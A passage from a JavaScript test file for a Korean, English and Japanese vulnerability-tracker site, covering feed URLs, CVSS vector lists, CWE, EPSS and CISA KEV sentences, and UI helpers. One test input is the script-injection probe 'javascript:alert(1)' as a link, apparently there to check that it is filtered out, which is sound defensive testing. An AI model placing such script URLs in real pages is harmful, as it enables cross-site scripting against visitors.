  assert.equal(feed.href, '/feed.xml?products=OpenSSH,Windows%20%EA%B7%B8%EB%A6%BC%ED%8C%90,C%2B%2B%20%26%20Co%2FLib%3F,nginx');
  const read = readQuery(new URL(feed.href, 'https://patchticker.com').searchParams);
  assert.deepEqual(read.names, ['OpenSSH', 'Windows 그림판', 'C++ & Co/Lib?', 'nginx']);
  assert.equal(feed.left, 0);
  assert.equal(productFeed(['nginx'], 'en').href, '/en/feed.xml?products=nginx');
});

test('the products feed address: no names is no address; a comma, a repeat and the 30-name limit are handled', () => {
  assert.equal(productFeed([], 'ko'), null);
  assert.equal(productFeed(['  ', ','], 'ko'), null);
  // a name's own comma would split it in two at the feed: it becomes a space, which the feed's productKey drops anyway
  assert.deepEqual(productFeed(['Foo, Inc.'], 'ko').names, ['Foo Inc.']);
  // one productKey is one ask: "OpenSSH" and "openssh" are sent once, the first spelling kept
  assert.deepEqual(productFeed(['OpenSSH', 'openssh', 'nginx'], 'ko').names, ['OpenSSH', 'nginx']);
  const many = Array.from({ length: 34 }, (_, n) => `product ${n}`);
  const feed = productFeed(many, 'en');
  assert.equal(feed.names.length, FEED_NAMES);
  assert.equal(feed.left, 4);
  assert.equal(readQuery(new URL(feed.href, 'https://patchticker.com').searchParams).names.length, FEED_NAMES); // not a 400
  assert.equal(FEED_NAMES, Number(/^const MAX_NAMES = (\d+);/m.exec(readFileSync(new URL('../edge/check.mjs', import.meta.url), 'utf8'))[1]));
});

test('a Japanese reader gets the English twin of every Korean and English pair, and the Japanese addresses', async () => {
  const doc = JSON.parse(JSON.stringify({ incidents: [{ id: 'CVE-2026-1', summary: { ko: { title: '가' }, en: { title: 'A' }, products: ['X'] },
    quick_title: { ko: { title: '나' }, en: { title: 'B' } } }], products: [{ id: 'x:y', ko: '와이', en: 'Y' }], list: ['ko', 'en'] }), withJapanese);
  const [i] = doc.incidents;
  assert.equal(titleOf(i, 'ja'), 'A');
  assert.equal(i.quick_title.ja.title, 'B');
  assert.equal(doc.products[0].ja, 'Y');
  assert.deepEqual(doc.list, ['ko', 'en']); // arrays stay as they are
  assert.deepEqual(JSON.parse('{"ko":1,"en":2,"ja":3}', withJapanese), { ko: 1, en: 2, ja: 3 }); // a Japanese twin of its own stays
  assert.equal(feedPath('ja'), '/ja/feed.xml');
  assert.equal(feedPath('ja', 'all'), '/ja/feed/all.xml');
  assert.equal(langPrefix('ko'), '');
  assert.deepEqual(LANGS, ['ko', 'en', 'ja']);
});

test('a Board that turns Japanese after a plain parse gets the same twins in place as the reviver gives', () => {
  const text = JSON.stringify({ incidents: [{ id: 'CVE-2026-1', summary: { ko: { title: '가', cves: [{ ko: '다', en: 'C' }] }, en: { title: 'A' } },
    quick_title: { ko: { title: '나' }, en: { title: 'B' } } }], products: [{ id: 'x:y', ko: '와이', en: 'Y' }], own: { ko: 1, en: 2, ja: 3 }, list: ['ko', 'en'] });
  const doc = JSON.parse(text);
  assert.equal(giveJapanese(doc), doc); // in place: the Board's state keeps its references
  assert.deepEqual(doc, JSON.parse(text, withJapanese));
  assert.equal(titleOf(doc.incidents[0], 'ja'), 'A');
  assert.equal(giveJapanese(null), null);
});

test('statusCounts: today from local midnight, the week from the file\'s since, Board Incidents only', () => {
  const at = (d) => ({ id: `CVE-2026-${d}`, cves: [`CVE-2026-${d}`], first_seen: new Date(2026, 10, d, 1).toISOString() });
  const story = { id: 'https://news.ycombinator.com/item?id=1', cves: [], first_seen: new Date(2026, 10, 17, 2).toISOString() };
  const list = [at(17), at(12), at(1), story]; // today, earlier this week, older than the window, off the Board
  assert.deepEqual(statusCounts(list, new Date(2026, 10, 10, 15).toISOString(), new Date(2026, 10, 17, 15)), { today: 1, week: 2 });
});

// A product or search filter states its answer ("Gitea: 최근 7일 2건 · 위험 2 · 공격 보고 없음").
test('answerCounts counts the filtered list by Risk level and attacks, as the rows show them', () => {
  const list = [
    { id: 'a', cvss: 9.8 }, // 긴급 by score
    { id: 'b', cvss: 5.0, kev: true }, // 긴급 by attack, whatever the score
    { id: 'c', cvss: 7.5 },
    { id: 'd', cvss: 4.0 },
    { id: 'e' }, // no score yet: 참고, as its dashed sign
  ];
  assert.deepEqual(answerCounts(list), { total: 5, highest: 2, high: 1, notice: 2, exploited: 1 });
  assert.deepEqual(answerCounts([]), { total: 0, highest: 0, high: 0, notice: 0, exploited: 0 });
});

// Source lists fold a kind past MENTIONS_SHOWN links, whatever its sites; the summary names its first sites.
test('mentionGroups: by kind in the Lead order, folding past two links', () => {
  const m = (kind, url) => ({ kind, url });
  const groups = mentionGroups([
    m('repo', 'https://github.com/a'), m('writeup', 'https://www.aikido.dev/x'), m('writeup', 'https://hadrian.io/y'),
    m('writeup', 'https://openjdk.org/z'), m('discussion', 'https://news.ycombinator.com/item?id=1'),
    m('discussion', 'https://seclists.org/2'), m('odd', 'https://e.example/'), m('writeup', 'https://hadrian.io/w'),
  ]);
  assert.deepEqual(groups.map((g) => [g.kind, g.list.length, g.fold]), [['writeup', 4, true], ['discussion', 2, false], ['repo', 1, false], ['odd', 1, false]]);
  assert.deepEqual(groups[0].sites, ['aikido.dev', 'hadrian.io', 'openjdk.org']); // distinct, www. dropped, first met first
  assert.equal(MENTIONS_SHOWN, 2);
  assert.deepEqual(mentionGroups([]), []);
  assert.equal(WORDS.ko.mentionsMany('분석 글', groups[0].sites, 4), '분석 글 4건: aikido.dev, hadrian.io 외');
  assert.equal(WORDS.en.mentionsMany('Write-up', ['a.io'], 3), 'Write-up (3): a.io');
  assert.equal(WORDS.ja.mentionsMany('解説記事', ['a.io', 'b.io'], 3), '解説記事 3件: a.io、b.io');
});

test('listboxStep: arrows stop at the ends, Home/End jump, typed letters find a label and cycle (정렬 menu, 11-19)', () => {
  const labels = ['Newest', 'Highest risk', 'Highest CVSS'];
  assert.equal(listboxStep('ArrowDown', 0, labels), 1);
  assert.equal(listboxStep('ArrowDown', 2, labels), 2);
  assert.equal(listboxStep('ArrowUp', 0, labels), 0);
  assert.equal(listboxStep('Home', 2, labels), 0);
  assert.equal(listboxStep('End', 0, labels), 2);
  assert.equal(listboxStep('x', 0, labels), -1); // no typed text: a key the listbox leaves alone
  assert.equal(listboxStep('h', 0, labels, 'h'), 1);
  assert.equal(listboxStep('h', 1, labels, 'h'), 2); // the same letter again: the next match
  assert.equal(listboxStep('h', 2, labels, 'h'), 1); // and round
  assert.equal(listboxStep('c', 1, labels, 'highest c'), 2); // a burst matches a longer start
  assert.equal(listboxStep('z', 0, labels, 'z'), -1);
  assert.equal(listboxStep('c', 0, ['최신순', '위험도순', 'CVSS 높은순'], 'c'), 2);
});

test('listboxStep keys the language and RSS menus too: from no entry focused (-1), the arrows land on the first', () => {
  const entries = ['a', 'button', 'a', 'button']; // RSS: each feed's link and its 복사 button; only the count is read
  assert.equal(listboxStep('ArrowDown', -1, entries), 0);
  assert.equal(listboxStep('ArrowUp', -1, entries), 0);
  assert.equal(listboxStep('End', -1, entries), 3);
  assert.equal(listboxStep('Home', 3, entries), 0);
  assert.equal(listboxStep('Enter', 1, entries), -1); // Enter, Tab and Escape stay the browser's
  assert.equal(listboxStep('Tab', 1, entries), -1);
  assert.equal(listboxStep('Escape', 1, entries), -1);
});

// Four @fastify plugins published within 13 minutes on 11-21 stood as four rows; one npm scope's packages of a day
// fold like a vendor's push, each still its own Incident (the merge into one Incident was reverted).
const scoped = (n, id, published) => ({ id: `CVE-2026-13${n}`, cves: [`CVE-2026-13${n}`], first_seen: '2026-11-21T17:00:00Z', published,
  cvss: 7.5, products: [{ id, name: id.split(':')[1] }], mentions: [], brief: { text: '' } });
const FASTIFY = [['middie', '16:46'], ['swagger-ui', '16:50'], ['rate-limit', '16:54'], ['express', '16:59']]
  .map(([p, t], n) => scoped(n, `@fastify/${p}:@fastify/${p}`, `2026-11-21T${t}:00Z`));

test("one npm scope's packages of a day fold as the scope, named without its @", () => {
  const core = scoped(9, 'fastify:fastify', '2026-11-21T16:48:00Z'); // the unscoped core package: its own vendor
  const hapi = scoped(8, '@hapi/hapi:@hapi/hapi', '2026-11-21T16:52:00Z');
  const [fold, ...rest] = foldByVendor([...FASTIFY, core, hapi], 3, utcDay);
  assert.deepEqual([fold.vendor, fold.fold, fold.incidents.length], ['@fastify', '@fastify 2026-11-21', 4]);
  assert.deepEqual(rest, [core, hapi]);
  assert.deepEqual(FASTIFY.map(vendorOf), ['@fastify', '@fastify', '@fastify', '@fastify']);
  assert.equal(vendorName('@fastify'), 'Fastify');
  // A vendor that names the scope's package elsewhere keeps its vendor; a bare "@vendor" is as it was.
  assert.equal(vendorOf(scoped(7, 'tenseijs:@tensei/media', '2026-11-16T11:51:00Z')), 'tenseijs');
  assert.equal(vendorOf(scoped(6, '@libp2p:gossipsub', '2026-11-17T19:10:00Z')), '@libp2p');
  assert.equal(vendorOf(scoped(5, 'ibm:qradar', '2026-11-17T19:10:00Z')), 'ibm');
});

test("one npm scope's packages count as the same for the Highlights", () => {
  const [express, middie] = [FASTIFY[3], FASTIFY[0]];
  assert.ok(sameKeys(express).includes('@fastify') && sameKeys(middie).includes('@fastify'));
});

// The Incident page's 세부 정보, in its order: the shown score's vector as one list (none under score_by), the CWEs, the
// patch status, EPSS, the ransomware word, the due day. An absent field gives nothing; a value outside the words
// gives nothing (never a guess).
const V31 = { by: 'x', version: '3.1', score: 9.8, parts: { A: 'H', AC: 'L', AV: 'N', C: 'H', I: 'H', PR: 'N', S: 'U', UI: 'N' } };
const V40 = { by: 'x', version: '4.0', score: 9.8, parts: { AC: 'L', AT: 'N', AV: 'A', PR: 'L', SA: 'N', SC: 'H', SI: 'L', UI: 'P', VA: 'N', VC: 'N', VI: 'N' } };
const oneVector = (vectors, extra = {}) => ({ cves: ['CVE-1'], cvss: 9.8, cve_facts: { 'CVE-1': { vectors } }, ...extra });
test('the 세부 정보 says the vector as a list, the CWEs, the patch status, EPSS and the catalog\'s fields', () => {
  // The eight base metrics of 3.x, Scope among them, headed by the version on one CVE
  assert.deepEqual(detailSentences(oneVector([V31]), 'ko'), [{ dl: { head: 'CVSS 3.1 기준', rows: [['공격 경로', '네트워크'], ['필요 권한', '필요 없음'],
    ['사용자 동작', '필요 없음'], ['복잡도', '낮음'], ['영향 범위', '변경 없음'], ['기밀성', '높음'], ['무결성', '높음'], ['가용성', '높음']] } }]);
  // 4.0: its own metrics, the other systems' impact where one is not None
  assert.deepEqual(detailSentences(oneVector([V40]), 'en'), [{ dl: { head: 'CVSS 4.0', rows: [['Attack vector', 'Adjacent network'], ['Privileges required', 'Low'],
    ['User interaction', 'Passive'], ['Attack complexity', 'Low'], ['Attack requirements', 'None'], ['Confidentiality', 'None'], ['Integrity', 'None'], ['Availability', 'None'],
    ['Confidentiality, other systems', 'High'], ['Integrity, other systems', 'Low'], ['Availability, other systems', 'None']] } }]);
  assert.equal(detailSentences(oneVector([{ ...V40, parts: { ...V40.parts, SC: 'N', SI: 'N' } }]), 'ja')[0].dl.rows.length, 8);
  // the words that make an attack easier keep their mark
  assert.deepEqual(detailParts(oneVector([V31]), 'ko')[0].blocks[0].dl.rows[1][1], [{ tag: 'judge', kids: ['필요 없음'] }]);
  // the vector: 3.1 before 4.0 whatever the record's order; never 2.0, another score, or under score_by
  assert.equal(detailSentences(oneVector([V40, V31]), 'en')[0].dl.head, 'CVSS 3.1');
  for (const doc of [oneVector([{ ...V31, version: '2.0' }]), oneVector([{ ...V31, score: 7.5 }]), oneVector([V31], { score_by: { cvss: 9.8, record: 7.5 } })]) assert.deepEqual(detailSentences(doc, 'en'), []);
  // a group: the scored CVE's (top_cve), its id heading the list
  const group = { cves: ['CVE-1', 'CVE-2'], top_cve: 'CVE-2', cvss: 9.8, cve_facts: { 'CVE-1': { vectors: [{ ...V31, parts: { ...V31.parts, AV: 'L' } }] }, 'CVE-2': { vectors: [V31] } } };
  assert.deepEqual(['ko', 'en', 'ja'].map((l) => detailSentences(group, l)[0].dl.head), ['CVE-2 기준 (CVSS 3.1)', 'CVE-2 (CVSS 3.1)', 'CVE-2 (CVSS 3.1)']);
  // with no list, the other versions lead the run
  const odd = { ...group, cve_facts: { 'CVE-2': { vectors: [{ ...V31, parts: { ...V31.parts, AV: 'Z' } }, V40] } } };
  assert.deepEqual(detailSentences(odd, 'en'), ['CVE-2: The record also lists CVSS 4.0 9.8.']);
  const { S: _s, ...noScope } = V31.parts;
  for (const parts of [{ ...V31.parts, AV: 'Z' }, { ...V31.parts, C: 'P' }, { AV: 'N', C: 'H' }, noScope, { ...V31.parts, AC: 'M' }]) assert.deepEqual(detailSentences(oneVector([{ ...V31, parts }]), 'en'), []);
  for (const parts of [{ ...V40.parts, SC: 'X' }, { ...V40.parts, AT: 'X' }, { ...V40.parts, AT: undefined }]) assert.deepEqual(detailSentences(oneVector([{ ...V40, parts }]), 'en'), []);
  // CWEs: each id once over the CVEs, the record's English text without its id, never translated; one CVE with one or
  // two types: the sentence
  const cwes = { cves: ['CVE-1', 'CVE-2'], cve_facts: { 'CVE-1': { cwes: [{ cweId: 'CWE-78', description: 'CWE-78 OS Command Injection', lang: 'en', type: 'CWE' }] },
    'CVE-2': { cwes: [{ cweId: 'CWE-22', description: 'Path <traversal>' }, { cweId: 'CWE-78', description: 'CWE-78 another text' }, { cweId: 'CWE-1', description: 'CWE-1' }], cisa_cwes: [{ cweId: 'CWE-94', description: 'CWE-94' }] } } };
  assert.deepEqual(cweNames(cwes), [['CWE-78', 'OS Command Injection'], ['CWE-22', 'Path <traversal>'], ['CWE-1', '']]);
  const one = { cves: ['CVE-1'], cve_facts: { 'CVE-1': cwes.cve_facts['CVE-2'] } };
  assert.deepEqual(detailSentences({ ...one, cve_facts: { 'CVE-1': { cwes: one.cve_facts['CVE-1'].cwes.slice(0, 2) } } }, 'ko'), ['CVE 기록의 취약점 유형은 CWE-22(Path <traversal>), CWE-78(another text)입니다.']);
  for (const cve_facts of [undefined, null, 'x', { 'CVE-1': null }, { 'CVE-1': { cwes: 'x', vectors: 'x' } }, { 'CVE-1': { cwes: [{ description: 'no id' }] } }]) {
    assert.deepEqual(detailSentences({ cves: ['CVE-1'], cvss: 9.8, cve_facts }, 'en'), []);
  }
  // A group's types as a table, by how many CVEs carry each, ties by the id's number; one CVE of three types: no
  // count
  assert.deepEqual(detailSentences(cwes, 'ko'), [{ table: { cls: 'cwe', caption: '취약점 유형 3종 (CVE 2건, 한 CVE에 여러 유형이 있을 수 있음)', cols: ['유형', 'CWE', 'CVE 수'],
    rows: [['OS Command Injection', 'CWE-78', '2'], ['', 'CWE-1', '1'], ['Path <traversal>', 'CWE-22', '1']], open: 3, rest: '' } }]);
  assert.deepEqual(detailSentences(one, 'en'), [{ table: { cls: 'cwe', caption: '3 weakness types', cols: ['Type', 'CWE'],
    rows: [['', 'CWE-1'], ['Path <traversal>', 'CWE-22'], ['another text', 'CWE-78']], open: 3, rest: '' } }]);
  // the names table names an id in Korean and Japanese; the record's English text is marked English
  assert.deepEqual(detailParts(cwes, 'ko', null, { 'CWE-78': { ko: 'OS 명령 삽입' } })[0].blocks[0].table.rows.map((r) => r[0]), [['OS 명령 삽입'], [], [{ tag: 'en', kids: ['Path <traversal>'] }]]);
  // past seven types five stay open and the rest fold; CVEs with none are counted in the caption
  const many = { cves: ['CVE-1', 'CVE-2', 'CVE-3'], cve_facts: { 'CVE-1': { cwes: [1, 2, 3, 4, 5, 6, 7, 8].map((n) => ({ cweId: `CWE-${n}`, description: `T${n}` })) }, 'CVE-2': { cwes: [{ cweId: 'CWE-8' }] } } };
  const [{ table }] = detailSentences(many, 'ja');
  assert.deepEqual([table.caption, table.rows[0], table.open, table.rows.length, table.rest],
    ['脆弱性タイプ 8種 (CVE 3件、1つの CVE に複数該当する場合あり、タイプ未記載 1件)', ['T8', 'CWE-8', '2'], 5, 8, '残り3種を表示']);
  assert.equal(detailSentences({ ...many, cves: ['CVE-1', 'CVE-2'] }, 'ko')[0].table.caption, '취약점 유형 8종 (CVE 2건, 한 CVE에 여러 유형이 있을 수 있음)');
  // the patch status (unknown and any other value: none), EPSS with FIRST's day, the catalog's words and due day
  assert.deepEqual(['fixed', 'unpatched', 'eol', 'unknown', 'partial', 'vendor_side', 'toString'].map((patch_status) => detailSentences({ cves: [], patch_status }, 'ko')).flat(),
    ['수정 버전이 나와 있습니다.', '아직 확인된 수정 버전이 없습니다.', '제조사 지원이 종료된 상태입니다.', '일부만 수정된 상태입니다.']);
  // partly fixed names no version, even beside the Summary's fixed one
  assert.deepEqual(detailSentences({ cves: [], patch_status: 'partial', summary: { fixed: '2.0.1' } }, 'en'), ['It is only partly fixed.']);
  const epss = { score_date: '2026-12-02T12:00:21Z', cves: { 'CVE-1': { epss: '0.04801', percentile: '0.89123' } } };
  assert.deepEqual(detailSentences({ cves: ['CVE-1'] }, 'ko', epss), ['2026-12-02 FIRST EPSS 기준 30일 내 악용 예측 확률은 4.80%(백분위 89.1)입니다.']);
  assert.deepEqual(detailSentences({ cves: ['CVE-1'] }, 'ko', { cves: { 'CVE-1': { epss: '0.5' } } }), ['FIRST EPSS 기준 30일 내 악용 예측 확률은 50.00%입니다.']); // no day, no percentile: no "()"
  assert.deepEqual(detailSentences({ cves: ['CVE-1', 'CVE-2'] }, 'en', epss), ['CVE-1: Under FIRST EPSS (2026-12-02), the predicted probability of exploitation within 30 days is 4.80% (percentile 89.1).']);
  assert.deepEqual(detailSentences({ cves: ['CVE-1'] }, 'en', { cves: { 'CVE-1': { epss: '0.5' } } }), ['Under FIRST EPSS, the predicted probability of exploitation within 30 days is 50.00%.']);
  assert.deepEqual(detailSentences({ cves: ['CVE-1'] }, 'ja', { cves: { 'CVE-1': { epss: '0.5' } } }), ['FIRST EPSS では、30日以内に悪用される予測確率は 50.00% です。']); // です after ASCII: a space
  const kev = { cves: ['CVE-1', 'CVE-2', 'CVE-3'], kev_fields: { 'CVE-1': { ransomware: 'Unknown', due: '2026-12-04' }, 'CVE-3': { ransomware: 'Known', due: '2026-12-04' }, 'CVE-2': { ransomware: 'Maybe', due: 'soon' } } };
  assert.deepEqual(detailSentences(kev, 'ko'), ['CVE-1: CISA KEV 목록에서 랜섬웨어 악용 여부는 알려지지 않았습니다.', 'CVE-3: CISA KEV 목록에서 랜섬웨어 악용 사례가 확인된 취약점입니다.',
    'CVE-1, CVE-3: CISA가 미국 연방 기관에 정한 조치 기한은 2026-12-04입니다.']);
  assert.deepEqual(detailSentences({ cves: ['CVE-1'], kev_fields: { 'CVE-1': { ransomware: 'Known', due: '2026-12-04', action: 'Apply mitigations.' } } }, 'en'),
    ['The CISA KEV catalog records known ransomware use.', 'The due date CISA set for US federal agencies is 2026-12-04.']); // never the required action
  assert.deepEqual(['fixed', 'unpatched', 'eol'].map((patch_status) => detailSentences({ cves: [], patch_status }, 'en')).flat(),
    ['A fixed version is available.', 'No fixed version has been confirmed yet.', 'Vendor support has ended.']);
  assert.deepEqual(detailSentences({ cves: [], patch_status: 'unpatched' }, 'ja'), ['修正バージョンはまだ確認されていません。']);
  assert.deepEqual(detailSentences({ cves: ['CVE-1'], kev_fields: { 'CVE-1': { ransomware: 'Known' } } }, 'ja'), ['CISA KEV カタログで、ランサムウェアによる悪用が確認されています。']);
  assert.deepEqual(detailSentences({ cves: ['CVE-1'], kev_fields: { 'CVE-1': { ransomware: 'Unknown' } } }, 'en'), ['The CISA KEV catalog lists ransomware use as unknown.']);
  // the order of the section: the list, CWE, patch, EPSS, ransomware, due
  const all = { ...oneVector([V31]), patch_status: 'fixed', cve_facts: { 'CVE-1': { vectors: [V31], cwes: [{ cweId: 'CWE-287', description: 'CWE-287 Improper Authentication' }] } },
    kev_fields: { 'CVE-1': { ransomware: 'Unknown', due: '2026-11-30' } } };
  assert.deepEqual(detailSentences(all, 'en', epss).map((x) => (x.dl ? 'list' : x.slice(0, 12))), ['list', 'The CVE reco', 'A fixed vers', 'Under FIRST ', 'The CISA KEV', 'The due date']);
});

// Every combination of the metrics, CVSS 3.x and 4.0 (with SC, SI, SA), in the three languages, gives one whole list:
// a label and a value on every row, no "undefined", no empty part.
test('every CVSS combination gives one whole list in every language', () => {
  const triples = ['H', 'L', 'N'].flatMap((a) => ['H', 'L', 'N'].flatMap((b) => ['H', 'L', 'N'].map((c) => [a, b, c])));
  let n = 0;
  for (const lang of LANGS) {
    for (const [version, uis, own] of [['3.0', 'NR', ['C', 'I', 'A']], ['3.1', 'NR', ['C', 'I', 'A']], ['4.0', 'NPA', ['VC', 'VI', 'VA']]]) {
      for (const AV of 'NALP') for (const PR of 'NLH') for (const UI of uis) for (const AC of 'LH') for (const X of version === '4.0' ? 'NP' : 'UC') {
        for (const t of triples) {
          for (const o of version === '4.0' ? triples : [null]) {
            const parts = { AV, PR, UI, AC, ...(version === '4.0' ? { AT: X } : { S: X }), ...Object.fromEntries(own.map((k, x) => [k, t[x]])), ...(o ? { SC: o[0], SI: o[1], SA: o[2] } : {}) };
            const said = detailSentences(oneVector([{ version, score: 9.8, parts }]), lang);
            assert.equal(said.length, 1, `${lang} ${version} ${JSON.stringify(parts)}`);
            assert.equal(said[0].dl.rows.length, o && o.some((l) => l !== 'N') ? 11 : 8, `${lang} ${version} ${JSON.stringify(parts)}`);
            for (const x of [said[0].dl.head, ...said[0].dl.rows.flat()]) assert.ok(typeof x === 'string' && x.trim() && !/undefined|null/.test(x), `${lang} ${version}: ${x}`);
            n += 1;
          }
        }
      }
    }
  }
  assert.ok(n > 3 * 4 * 3 * 2 * 2 * 27 * 27); // every case ran
});

// The sentences the page's further fields give, in the section's order; the products, the sources and the Nuclei
// templates no longer (the tag line, the links' head and the links say them).
test('the 세부 정보 says the other versions, the group scores, the fixed version and the distributions; no products, sources or templates', () => {
  const d = (doc, lang = 'ko', epss = null) => detailSentences({ cves: ['CVE-1'], ...doc }, lang, epss);
  // The products and operating systems are the tag line's
  assert.deepEqual(d({ summary: { products: ['OpenSSH'], platforms: ['Linux'], ko: { names: ['OpenSSH'] } } }), []);
  // the other versions of the shown vector's CVE, after its list, each once, 3.x and 4.0 only; none without a shown vector
  const V20 = { by: 'x', version: '2.0', score: 10, parts: { AV: 'N' } };
  const versions = { cvss: 9.8, cve_facts: { 'CVE-1': { vectors: [V40, V31, { ...V31, version: '3.0' }, { ...V31, version: '3.0' }, V20] } } };
  assert.deepEqual(d(versions, 'ko').slice(1), ['다른 버전 점수로 CVSS 4.0 9.8, CVSS 3.0 9.8도 기록되어 있습니다.']);
  assert.deepEqual(d(versions, 'en').slice(1), ['The record also lists CVSS 4.0 9.8, CVSS 3.0 9.8.']);
  assert.deepEqual(d(versions, 'ja').slice(1), ['別バージョンのスコアとして CVSS 4.0 9.8、CVSS 3.0 9.8 も記録されています。']);
  assert.equal(d({ cvss: 9.8, cve_facts: { 'CVE-1': { vectors: [V31, V20] } } }, 'en').length, 1); // 2.0 alone left: no sentence
  assert.deepEqual(d({ cvss: 10, cve_facts: { 'CVE-1': { vectors: [V31, V20] } } }, 'en'), []); // no 3.x or 4.0 vector holds the shown 10: none
  // a group's scores: up to three listed, four on the range and the scored CVE; some unscored: said of the scored ones
  const scores = (cves, s) => ({ cves, top_cve: cves[0], cvss: s[0], cve_scores: Object.fromEntries(cves.map((c, k) => [c, { cvss: s[k] }])) });
  assert.deepEqual(d(scores(['CVE-1', 'CVE-2'], [6.5, 4]), 'ko'), ['묶인 2건은 CVE-1(6.5), CVE-2(4.0)입니다.']);
  assert.deepEqual(d(scores(['CVE-1', 'CVE-2'], [6.5, 4]), 'ja'), ['含まれる CVE 2件は CVE-1 (6.5)、CVE-2 (4.0) です。']); // half-width, then です's space
  assert.deepEqual(d(scores(['CVE-1', 'CVE-2', 'CVE-3', 'CVE-4'], [9.8, 4, 6, 2.8]), 'en'), ['The 4 CVEs score CVSS 2.8–9.8, led by CVE-1.']);
  assert.deepEqual(d(scores(['CVE-1', 'CVE-2', 'CVE-3', 'CVE-4'], [9.8, 4, 6, 2.8]), 'ja'), ['含まれる CVE 4件は CVSS 2.8〜9.8、最高 CVE-1 です。']);
  const ids = (s) => ['CVE-1', 'CVE-2', 'CVE-3', 'CVE-4', 'CVE-5'].slice(0, s.length);
  assert.deepEqual(d(scores(ids([9.8, 4, null, 2.8]), [9.8, 4, null, 2.8])), ['묶인 4건 중 점수가 확인된 3건은 CVE-1(9.8), CVE-2(4.0), CVE-4(2.8)입니다.']);
  assert.deepEqual(d(scores(ids([6.5, null]), [6.5, null]), 'en'), ['Of the 2 CVEs, 1 is scored: CVE-1 (6.5).']);
  assert.deepEqual(d(scores(ids([6.5, null, 4]), [6.5, null, 4]), 'en'), ['Of the 3 CVEs, 2 are scored: CVE-1 (6.5), CVE-3 (4.0).']);
  assert.deepEqual(d(scores(ids([9.8, 4, null, 2.8, 5]), [9.8, 4, null, 2.8, 5]), 'ja'), ['含まれる CVE 5件のうち、スコアが確認された4件は CVSS 2.8〜9.8、最高 CVE-1 です。']);
  assert.deepEqual(d(scores(ids([null, null]), [null, null])), []); // none scored
  // Fixed with the table of fixed versions (four lines or more) under 대처법, nothing; unpatched stays
  const line = (n) => ({ for: `x ${n}`, version: `${n}.1` });
  assert.deepEqual(d({ patch_status: 'fixed', summary: { fixed: '4.5.0', fixes: [line(4), line(3)] } }), ['수정 버전은 x 4 4.1, x 3 3.1입니다.']);
  assert.deepEqual(d({ patch_status: 'fixed', summary: { fixed: '10.6p2' } }, 'en'), ['Fixed in 10.6p2.']);
  for (const lang of LANGS) assert.deepEqual(d({ patch_status: 'fixed', summary: { fixed: '9', fixes: [1, 2, 3, 4].map(line) } }, lang), [], lang);
  assert.deepEqual(d({ patch_status: 'fixed', summary: { fixed: '1.2', fixes: [] } }, 'ja'), ['修正バージョンは 1.2 です。']); // a marked version still takes です's space
  assert.deepEqual(d({ patch_status: 'unpatched', summary: { fixed: '9', fixes: [1, 2, 3, 4].map(line) } }), ['아직 확인된 수정 버전이 없습니다.']);
  // the distributions' rows: one unit of groups (its own tests below); a later update is on its row alone, no
  // sentence after the groups
  const row = (label, state, version, later) => ({ distro: label.split(' ')[0], label, package: 'openssh', state, version, ...(later ? { later } : {}) });
  const rows = [row('U 24', 'fixed', '1:9', { notice: 'USN-1-2', version: '1:9.1' }), row('U 22', 'not_fixed'), row('A 3', 'not_affected'), row('A 2', 'fixed', '10')];
  for (const lang of ['ko', 'en', 'ja']) {
    const said = d({ distro_rows: rows }, lang);
    assert.equal(said.length, 1, lang);
    assert.deepEqual(said[0].groups.map((g) => g.name), ['U', 'A']);
    assert.equal(said[0].groups[0].rows.find((r) => r.later).later.notice, 'USN-1-2');
  }
  assert.equal(d({ distro_rows: rows })[0].lead, '배포판별 openssh 패키지:');
  // The sources and the Nuclei templates are no sentences; the links' section's head counts the sources by kind
  const m = (kind, url) => ({ kind, url });
  const mentions = [m('cve_record', 'https://www.cve.org/x'), m('writeup', 'https://a.com/1'), m('writeup', 'https://www.b.com/2'), m('writeup', 'https://c.com/3'),
    m('repo', 'https://github.com/x'), m('odd', 'https://d.com'), m('writeup', 'javascript:alert(1)'), m('advisory', 'https://e.com')];
  assert.deepEqual(d({ mentions, nuclei_templates: { 'CVE-1': ['https://h/a/CVE-1.yaml'] } }), []);
  assert.deepEqual(LANGS.map((l) => refsHead({ cves: [], mentions }, l)), ['참고 자료 · 보안 공지 1건 · 분석 글 3건 · 저장소 1건', 'References · 1 advisory · 3 write-ups · 1 repository',
    '参考情報 · セキュリティアドバイザリ 1件 · 解説記事 3件 · リポジトリ 1件']);
  assert.equal(refsHead({ cves: [], mentions: mentions.slice(0, 1) }, 'ko'), '참고 자료');
});

// The code marks a few values strong and a version unbroken; a document's own text never does (the marks are taken
// out of it first), and the plain sentences hold none.
test('the 세부 정보 marks its values, never from the document', () => {
  const MARK = /[\uE000-\uE005]/; // the strong, unbroken and judge pairs
  const doc = { cves: ['CVE-1'], patch_status: 'fixed', summary: { products: ['P\uE000x\uE001'], platforms: [], fixed: '1.2\uE003' },
    cve_facts: { 'CVE-1': { cwes: [{ cweId: 'CWE-79', description: 'CWE-79 X' }] } },
    kev_fields: { 'CVE-1': { ransomware: 'Known', due: '2026-12-01' } } };
  const epss = { score_date: '2026-12-02', cves: { 'CVE-1': { epss: '0.5', percentile: '0.9' } } };
  const units = detailGroups(doc, 'en', epss).flatMap((g) => g.units);
  const shown = (x) => x.replace(/\uE000/g, '<').replace(/\uE001/g, '>').replace(/\uE002/g, '{').replace(/\uE003/g, '}');
  assert.deepEqual(units.map(shown), ['The CVE record gives the weakness type as <CWE-79> (X).', 'Fixed in <{1.2}>.',
    'Under FIRST EPSS (2026-12-02), the predicted probability of exploitation within 30 days is <50.00%> (percentile 90.0).',
    'The CISA KEV catalog records <known ransomware use>.', 'The due date CISA set for US federal agencies is <2026-12-01>.']);
  assert.ok(detailSentences(doc, 'en', epss).every((x) => !MARK.test(x)));
  // the labels in the three languages; Japanese EPSS with its percentile, half-width
  assert.deepEqual(['ko', 'en', 'ja'].map((lang) => detailGroups(doc, lang, epss).map((g) => g.label)),
    [['취약점 유형', '수정 현황', '악용 위험'], ['Weakness types', 'Fix status', 'Exploitation risk'], ['脆弱性タイプ', '修正状況', '悪用リスク']]);
  assert.ok(detailSentences(doc, 'ja', epss).includes('2026-12-02 時点の FIRST EPSS では、30日以内に悪用される予測確率は 50.00%(パーセンタイル 90.0) です。'));
  assert.equal(doc.summary.products[0], 'P\uE000x\uE001'); // the document itself is left as it was
});

test('the 세부 정보 holds at most ten units', () => {
  const doc = { cves: ['CVE-1', 'CVE-2'], top_cve: 'CVE-1', cvss: 9.8, patch_status: 'fixed',
    summary: { products: ['P'], platforms: ['Linux'], fixed: '2' },
    cve_scores: { 'CVE-1': { cvss: 9.8 }, 'CVE-2': { cvss: 5 } },
